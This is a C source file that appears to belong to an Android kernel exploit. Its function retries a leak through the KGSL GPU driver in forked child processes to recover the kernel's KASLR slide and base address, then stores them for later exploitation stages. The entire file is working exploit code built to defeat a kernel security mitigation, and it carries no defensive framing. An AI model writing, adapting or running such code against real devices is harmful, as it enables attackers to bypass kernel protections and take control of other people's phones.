#include "common.h"

#define SLIDE_CHILD_ATTEMPTS 64
#define SLIDE_CHILD_MAX_SEC 12

struct slide_child_shared {
  volatile uint64_t slide;
  volatile int ok;
  volatile int status;
};

int slide_leak_kernel_base(void) {
  struct slide_child_shared *sh = mmap(NULL, 0x1000,
                                       PROT_READ | PROT_WRITE,
                                       MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  if (sh == MAP_FAILED) {
    pr_error("slide: shared mmap failed errno=%d\n", errno);
    return 0;
  }

  for (int attempt = 1; attempt <= SLIDE_CHILD_ATTEMPTS; attempt++) {
    memset(sh, 0, sizeof(*sh));
    pid_t pid = fork();
    if (pid < 0) {
      pr_warning("slide: fork failed errno=%d\n", errno);
      usleep(200000);
      continue;
    }
    if (pid == 0) {
      pin_to_core(CORE);
      uint64_t slide = 0;
      int ok = kgsl_kaslr_leak(&slide);
      sh->slide = slide;
      sh->ok = ok;
      _exit(ok ? 0 : 1);
    }
    int st = 0;
    int waited = 0;
    for (;;) {
      pid_t w = waitpid(pid, &st, WNOHANG);
      if (w == pid) {
        sh->status = st;
        break;
      }
      if (w < 0) {
        sh->status = -1;
        break;
      }
      if (waited++ >= SLIDE_CHILD_MAX_SEC * 10) {
        kill(pid, SIGKILL);
        waitpid(pid, &st, 0);
        sh->status = -2;
        break;
      }
      usleep(100000);
    }
    if (sh->ok) {
      uint64_t slide = sh->slide;
      if ((slide & 0x1fffffULL) == 0 && slide < 0x2000000000ULL) {
        kaslr_base = KIMAGE_TEXT_BASE + slide;
        kaslr_slide = slide;
        kaslr_done = 1;
        pr_success("slide-kaslr-ok pid=%d base=%016llx slide=%016llx "
                   "attempt=%d\n",
                   getpid(), (unsigned long long)kaslr_base,
                   (unsigned long long)kaslr_slide, attempt);
        munmap(sh, 0x1000);
        return 1;
      }
    }
    pr_warning("slide attempt %d/%d failed (status=0x%x)\n", attempt,
               SLIDE_CHILD_ATTEMPTS, (unsigned)sh->status);
    usleep(100000);
  }
  munmap(sh, 0x1000);
  return 0;
}
